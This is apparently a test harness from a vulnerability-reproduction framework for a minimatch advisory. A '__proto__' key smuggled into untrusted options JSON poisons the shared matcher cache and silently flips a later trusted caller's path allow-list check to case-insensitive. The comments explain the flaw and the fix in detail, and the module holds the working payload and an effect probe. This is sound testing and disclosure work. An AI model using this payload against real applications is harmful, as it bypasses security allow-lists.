'use strict';
// minimatch GHSA-3924-r96c-gp9w / CVE-2026-141514:
// "Proto Key Bypasses Cache-Key Weighting in minimatch's Shared Matcher Cache".
//
// App pattern: a long-lived process uses the default, module-global minimatch()
// to evaluate glob patterns for security-relevant allow/deny decisions (path
// allow-lists, package-name filters). minimatch keeps a PROCESS-GLOBAL cache of
// compiled matchers keyed by (optionsKey(options), pattern), and two independent
// code paths in the same process share that cache.
//
// The ATTACKER controls ONLY an `options` object built from untrusted JSON that
// one code path passes to minimatch() (e.g. user-supplied match preferences).
// By smuggling a `__proto__` key -- {"__proto__":{"nocase":true}} -- two
// cooperating flaws in 11.0.9 turn that into shared-cache poisoning:
//   * optionsKey() has no `case '__proto__'`, so the key falls through to the
//     default weight 0 -- the SAME key a later option-less call computes (0); and
//   * copyOptions() does `copy[k] = o[k]` onto a plain `{}` target, so assigning
//     copy['__proto__'] fires the real Object.prototype `__proto__` SETTER and
//     RE-PARENTS the copy onto {nocase:true}. The Minimatch built from that copy
//     is case-insensitive, and it is cached under the same key an option-less
//     call looks up.
// A later, SEPARATE, fully-trusted caller that matches the SAME pattern string
// with DEFAULT options then gets back the attacker's case-insensitive matcher:
// a case-sensitive-by-default decision is silently flipped for a bystander.
// Object.prototype itself is never mutated (the global prototype_pollution
// oracle, which watches builtin prototypes, cannot see this) -- the damage is
// scoped to the shared cache and is observed via __effect() on the bystander's
// returned boolean. 11.0.10 fixes copyOptions() with Object.create(null) so
// `__proto__` lands as a plain own key instead of re-parenting the copy.
//
// The harness performs only ordinary minimatch API calls and inspects the
// returned booleans. It adds no file/exec/eval/network logic of its own; every
// observable effect comes from minimatch package code.

module.exports = (lib, ctx) => {
  // minimatch's CJS namespace. require(pkg) already resolves to dist/commonjs;
  // fall back to an explicit require so the callable is always found.
  let api = lib;
  if (!api || (typeof api !== 'function' && typeof api.minimatch !== 'function')) {
    try { api = ctx.requirePkg('dist/commonjs/index.js'); } catch (e) { api = lib; }
  }
  const minimatch = typeof api === 'function' ? api : api.minimatch;
  const filter = (api && api.filter) || (lib && lib.filter);
  const matchHelper = (api && api.match) || (lib && lib.match);

  // Fixed, developer-chosen application config (NOT attacker-controlled): a path
  // allow-list where only lower-case "config/<name>.json" should match. The
  // victim/control files use an UPPER-CASE directory, so the correct,
  // case-sensitive-by-default answer is `false`; only a nocase matcher says
  // `true`.
  const SHARED_PATTERN = 'config/*.json';
  const VICTIM_FILE = 'CONFIG/app.json';   // upper-case dir: default (case-sensitive) => NO match
  const CONTROL_PATTERN = 'cache/*.json';  // a DIFFERENT pattern, never given attacker options
  const CONTROL_FILE = 'CACHE/app.json';

  // Sibling allow-list evaluated through the minimatch.filter() predicate API,
  // which also builds its matcher via the shared cache.
  const F_PATTERN = 'logs/*.txt';
  const F_VICTIM_FILE = 'LOGS/error.txt';
  const F_CONTROL_PATTERN = 'tmp/*.txt';
  const F_CONTROL_FILE = 'TMP/error.txt';

  // Pass the options object straight through (do NOT spread/clone it: that is
  // exactly the attacker's untrusted JSON, and the __proto__ own key must reach
  // minimatch intact, as it would arriving over the wire).
  const asOptions = (o) => (o && typeof o === 'object' && !Array.isArray(o)) ? o : {};

  // Bystander decision captured from the most recent entry call, for the probe.
  let probe = null;

  return {
    // PRIMARY vulnerable entry. Two independent callers share minimatch's
    // process-global matcher cache. arg0 = the untrusted options JSON the FIRST
    // (attacker-facing) caller supplies.
    cacheMatch: (optionsJson) => {
      probe = null;
      const opts = asOptions(optionsJson);
      // 1) Attacker-facing request: options built from untrusted JSON, matching
      //    the shared pattern. This is what populates / poisons the cache entry.
      const attacker = minimatch(VICTIM_FILE, SHARED_PATTERN, opts);
      // 2) Bystander request: a SEPARATE, trusted caller, SAME pattern string,
      //    DEFAULT options. Correct answer is false (case-sensitive by default).
      const victim = minimatch(VICTIM_FILE, SHARED_PATTERN);
      // 3) Control: identical upper/lower shape on a DIFFERENT, never-poisoned
      //    pattern -- stays false on every version, proving the baseline.
      const control = minimatch(CONTROL_FILE, CONTROL_PATTERN);
      probe = { kind: 'minimatch-cache', victim, control };
      return {
        attacker, victim, control,
        sharedPattern: SHARED_PATTERN, victimFile: VICTIM_FILE,
        controlPattern: CONTROL_PATTERN, controlFile: CONTROL_FILE,
      };
    },

    // Sibling: the SAME root cause reached through minimatch.filter(), whose
    // returned predicate compiles its matcher via the shared cache on first use.
    // arg0 = the untrusted options JSON the attacker-facing caller supplies.
    filterMatch: (optionsJson) => {
      probe = null;
      const opts = asOptions(optionsJson);
      const attacker = filter(F_PATTERN, opts)(F_VICTIM_FILE);   // attacker-facing predicate
      const victim = filter(F_PATTERN)(F_VICTIM_FILE);           // bystander, default options, same pattern
      const control = filter(F_CONTROL_PATTERN)(F_CONTROL_FILE); // never-poisoned baseline
      probe = { kind: 'minimatch-filter', victim, control };
      return {
        attacker, victim, control,
        sharedPattern: F_PATTERN, victimFile: F_VICTIM_FILE,
        controlPattern: F_CONTROL_PATTERN, controlFile: F_CONTROL_FILE,
      };
    },

    // Sibling: a single direct minimatch(file, pattern, options) decision. The
    // cache is still used, but a single caller only affects its OWN result, so
    // no cross-caller poisoning is observable from one call. args =
    // file, pattern, options JSON.
    match: (file, pattern, optionsJson) =>
      minimatch(String(file), String(pattern), asOptions(optionsJson)),

    // Sibling: minimatch.match(list, pattern, options) filters a list of paths.
    // It constructs a fresh Minimatch directly (no shared cache) -- a common
    // allow-list helper and a safe path. args = list JSON, pattern, options JSON.
    matchList: (listJson, pattern, optionsJson) => {
      const list = Array.isArray(listJson) ? listJson.map(String) : [String(listJson)];
      return matchHelper(list, String(pattern), asOptions(optionsJson));
    },

    // Effect probe: did a SEPARATE, default-options caller get back a poisoned
    // (case-insensitive) matcher from the shared cache? The bystander match of
    // an upper-case path against a lower-case pattern is false by default --
    // proven live by `control`, an identical upper/lower pair on a pattern that
    // never received attacker options. `victim === true` while `control ===
    // false` is only reachable when the shared cache entry for the pattern was
    // flipped to nocase: the advisory's cache poisoning. Object.prototype is
    // never touched, so this per-cache integrity break is invisible to the
    // global prototype_pollution oracle and is reported here instead.
    __effect: (_result, _ctx, _obs) => {
      const p = probe;
      if (!p) return { effect: false };
      const flipped = p.victim === true && p.control === false;
      return {
        effect: flipped,
        vector: p.kind,
        bystander_match: p.victim,
        control_match: p.control,
      };
    },
  };
};
